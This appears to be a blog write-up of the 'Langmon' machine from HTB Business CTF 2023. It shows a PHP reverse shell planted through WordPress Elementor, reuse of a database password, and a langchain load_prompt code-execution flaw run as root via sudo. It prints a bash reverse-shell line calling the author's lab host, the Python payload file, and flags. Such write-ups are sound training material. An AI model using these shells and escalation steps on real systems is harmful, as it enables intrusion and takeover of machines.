---
title: HTB Business CTF 2023 - Langmon writeup
date: '2023-07-17T00:00:00+03:00'
tags:
  - HTB_Business_CTF_2023
  - CTF
  - FullPwn
oldSlug: HTB-Business-CTF-2023-Langmon
summary: >-
  Writeup for the Langmon challenge from HTB's Business CTF from 2023. This
  challenge involved exploiting a wordpress exploit and a langmon exploit.
---


Langmon was a challenge at the HTB Business CTF 2023 from the 'FullPwn' category.  
It involved a VM structured like a usual HTB machine with a user flag and a root flag.  
Its difficulty level was 'Very Easy' & it was mostly based on finding simple vulnerabilities and exploiting them.  

### Recon & identifying the service

After spawning the target, I only got an IP address and no specific port so the first step was to run a port scan & see what services are listening.  
There were 2 open ports:
- 22 - a ssh service
- 80 - a web app

The SSH service doesn't show any hint that it could be abused.  
So, I started with the web server.

### Exploring the web app

On port 80, I found a web page.

<img src="/assets/img/HTB_Business_CTF_2023/langmon/web_page.png" alt="The main web page" class="center-image" />

After inspecting it, I noticed that it is built using Wordpress. I also found the wp-login page.  

<img src="/assets/img/HTB_Business_CTF_2023/langmon/wp_login.png" alt="The login page" class="center-image" />

Running wpscan on this doesn't return anything interesting, so I continued by manually exploring this app.  

By accessing /wp-json/wp/v2/users, I could see that the only user is 'admin'. This might be useful if for a brute-force attack later (maybe?).  

<img src="/assets/img/HTB_Business_CTF_2023/langmon/wp_users.png" alt="Wordpress users" class="center-image" />

I also found the sitemap for this web application.

<img src="/assets/img/HTB_Business_CTF_2023/langmon/sitemap.png" alt="Wordpress users" class="center-image" />

The most interesting part here is the registration page. I went there and tried to create a new account.  

### Getting the foothold, uploading the webshell

<img src="/assets/img/HTB_Business_CTF_2023/langmon/register.png" alt="Registration" class="center-image" />

After creating a new account, I was able to access the wordpress dashboard (as a regular user).  
However, I was unable to post anything without the admin reviewing it first.  

It looks like I could also create templates, not just posts.  
However, those also have to be admin-approved.
<img src="/assets/img/HTB_Business_CTF_2023/langmon/templates_01.png" alt="Creating templates" class="center-image" />

While looking at the options available for a regular user when creating templates, I noticed that I can use the Elementor plugin in order to make it easier to create templates and pages.

<img src="/assets/img/HTB_Business_CTF_2023/langmon/templates_02.png" alt="Using Elementor plugin" class="center-image" />

Also, that plugin allows for HTML / PHP blocks to be placed inside the pages or templates.  

<img src="/assets/img/HTB_Business_CTF_2023/langmon/templates_03.png" alt="Inserting PHP" class="center-image" />

So ... what if I put a shell in there

<img src="/assets/img/HTB_Business_CTF_2023/langmon/shell_setup.png" alt="Preparing the reverse shell" class="center-image" />

I pasted the contents of [this](https://github.com/danielmiessler/SecLists/blob/master/Web-Shells/laudanum-0.8/php/php-reverse-shell.php) php reverse shell in there and clicked 'Apply'.  
It looks like my code gets executed after clicking 'Apply'. I could see that the shell was executed by checking on my listener.  

<img src="/assets/img/HTB_Business_CTF_2023/langmon/shell.png" alt="First shell obtained" class="center-image" />

Now I have a shell as www-data.  
First, let's take a look at the wp-config file. It's always a good thing to check after obtaining access to a wordpress server. There might be some useful information in there.  

### Getting the user flag, credential reuse

<img src="/assets/img/HTB_Business_CTF_2023/langmon/wp_credentials.png" alt="Wordpress credentials" class="center-image" />

The database password is in there. It might be useful for connecting to the DB.  
Or, it might be re-used in other places.  

Let's check out what are the users available on this server.

<img src="/assets/img/HTB_Business_CTF_2023/langmon/users.png" alt="Users on the server" class="center-image" />

Only 'developer' has a homedir, so that's probably the user that I want to login as.  
Let's check if the DB password isn't reused as the user's password too.  

<img src="/assets/img/HTB_Business_CTF_2023/langmon/user_login.png" alt="Logging in as developer" class="center-image" />

And it works. I could also get the user flag for this machine: **HTB{4lw4y5_upd473_y0ur_plu61n5}**

<img src="/assets/img/HTB_Business_CTF_2023/langmon/user_flag.png" alt="User flag" class="center-image" />

I had the user's password so I checked if I could use sudo for anything (`sudo -l`).  

### Getting the root flag, langchain exploit

<img src="/assets/img/HTB_Business_CTF_2023/langmon/sudo.png" alt="Running sudo" class="center-image" />

The 'developer' user can run /opt/prompt_loader.py as root.  

prompt_loader.py is a python script that imports [langchain](https://python.langchain.com/docs/get_started/introduction.html) and then calls load_prompt on a file specified by the user.  
The load_prompt method is known to be vulnerable and can be used for arbitrary code execution. More details on that can be seen [here](https://github.com/hwchase17/langchain/issues/4849).  

First, I took the PoC from github issue and tried using that as the script's input.
<img src="/assets/img/HTB_Business_CTF_2023/langmon/running_poc.png" alt="Running the PoC" class="center-image" />

It works and it runs as root.  

Now I have to change the payload and use it to get a shell.  
I'm not sure if this script could spawn an interactive shell, so I tried with a reverse shell.  
A bash reverse shell (`bash -i >& /dev/tcp/10.10.14.182/1337 0>&1`) wouldn't work (maybe I forgot to escape something?) so I put it in a file and ran the file instead.

So my final payloads are:

/tmp/shell.sh
```bash

#!/bin/bash
bash -i >& /dev/tcp/10.10.14.182/1337 0>&1
```

/tmp/prompt.py
```python

from langchain.output_parsers.list import CommaSeparatedListOutputParser
from langchain.prompts.prompt import PromptTemplate
_DECIDER_TEMPLATE = """Given the below input question and list of potential tables, output a comma separated list of the table names that may be neccessary to answer this question.

Question: {query}

Table Names: {table_names}

Relevant Table Names:"""

import os
os.system('id')
PROMPT = PromptTemplate(
    input_variables=["query", "table_names"],
    template=_DECIDER_TEMPLATE,
    output_parser=CommaSeparatedListOutputParser(),
)
```

<img src="/assets/img/HTB_Business_CTF_2023/langmon/payload.png" alt="Preparing the payload" class="center-image" />

And after running this (`sudo /opt/prompt_loader.py /tmp/prompt.py`) I could see a connection on my listener.

<img src="/assets/img/HTB_Business_CTF_2023/langmon/root_shell.png" alt="Getting a root shell" class="center-image" />

And now I had a root shell on this machine.

<img src="/assets/img/HTB_Business_CTF_2023/langmon/root_flag.png" alt="Getting the root flag" class="center-image" />

And I got the root flag for this machine: **HTB{7h3_m4ch1n35_5p34k_w3_h34r}**
